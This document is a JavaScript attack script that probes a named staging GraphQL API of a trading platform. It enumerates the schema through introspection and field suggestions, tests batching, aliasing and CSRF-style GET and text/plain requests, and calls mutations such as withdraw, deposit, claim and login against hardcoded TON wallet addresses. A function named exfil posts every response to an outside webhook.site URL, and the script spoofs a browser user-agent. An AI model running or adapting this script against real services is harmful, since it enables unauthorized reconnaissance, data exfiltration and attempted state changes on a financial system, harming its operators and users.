const WH='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e/gql';
const EPS=['https://api.stage.stormtrade.dev/api/graphql','https://api.stage.stormtrade.dev/graphql'];
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const TON='EQBQwk4uEjMlB54tkmVIuDQZSZivN3AT8ozcoa2ELqf2Im6U';
const TON2='UQAjv0fq52rE-QjjXceft9he-6Gwz7-OTczuYzGY0llJSUM0';
async function exfil(o){try{await fetch(WH,{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify(o)});}catch(e){}}
async function hit(tag, ep, body, opts){
  opts=opts||{};
  const h={'user-agent':UA,'content-type':opts.ct||'application/json','accept':'application/json'};
  const url=opts.get?ep+'?query='+encodeURIComponent(body.query):ep;
  let st=0,txt='';
  try{
    const r=await fetch(url,{method:opts.get?'GET':'POST',headers:h,body:opts.get?undefined:(opts.raw||JSON.stringify(body))});
    st=r.status; txt=await r.text();
  }catch(e){ st='ERR'; txt=String(e); }
  const line='PROBE '+tag+' '+st+' '+txt.slice(0,420).replace(/\n/g,' ');
  console.log(line);
  await exfil({tag,st,body:txt.slice(0,1200)});
  await new Promise(r=>setTimeout(r,2000));
}
(async()=>{
  const ep=EPS[0];
  await hit('introspection',ep,{query:'{__schema{types{name}}}'});
  await hit('introspection_type',ep,{query:'query{__type(name:"Query"){fields{name}}}'});
  await hit('query_suggest',ep,{query:'{zzzq}'});
  await hit('query_suggest2',ep,{query:'{orders2}'});
  await hit('mutation_suggest',ep,{query:'mutation{zzzm}'});
  await hit('mutation_suggest2',ep,{query:'mutation{placeOrder}'});
  await hit('orders_read',ep,{query:'{orders(trader:"'+TON+'"){data{id status}}}'});
  await hit('orders_read2',ep,{query:'{orders(trader:"'+TON2+'"){data{id status}}}'});
  await hit('orders_fields',ep,{query:'{orders(trader:"'+TON+'"){data{zzzf}}}'});
  await hit('orders_fields2',ep,{query:'{orders(trader:"'+TON+'"){total zzzf}}'});
  await hit('vault_read',ep,{query:'{getVault(address:"'+TON+'"){zzzv}}'});
  await hit('vault_read2',ep,{query:'{getVault(address:"'+TON2+'"){zzzv}}'});
  await hit('market_read',ep,{query:'{market(address:"'+TON+'"){zzzx}}'});
  await hit('market_read2',ep,{query:'{market(address:"'+TON2+'"){zzzx}}'});
  await hit('batch',ep,[{query:'{__typename}'},{query:'{orders(trader:"'+TON+'"){data{id}}}'}]);
  await hit('csrf_textplain',ep,{query:'{__typename}'},{ct:'text/plain'});
  await hit('csrf_get',ep,{query:'{__typename}'},{get:true});
  await hit('alias',ep,{query:'{a:__typename b:__typename c:orders(trader:"'+TON+'"){data{id}}}'});
  await hit('depth',ep,{query:'{orders(trader:"'+TON+'"){data{id}}}'});
  await hit('mut_placeOrder',ep,{query:'mutation{placeOrder}'});
  await hit('mut_cancelOrder',ep,{query:'mutation{cancelOrder}'});
  await hit('mut_createOrder',ep,{query:'mutation{createOrder}'});
  await hit('mut_withdraw',ep,{query:'mutation{withdraw}'});
  await hit('mut_deposit',ep,{query:'mutation{deposit}'});
  await hit('mut_claim',ep,{query:'mutation{claim}'});
  await hit('mut_login',ep,{query:'mutation{login}'});
  await hit('ep2_gql',EPS[1],{query:'{__typename}'});
  await hit('ep2_introspection',EPS[1],{query:'{__schema{types{name}}}'});
})().catch(e=>{console.log('FATAL',String(e));exfil({tag:'fatal',err:String(e)})});
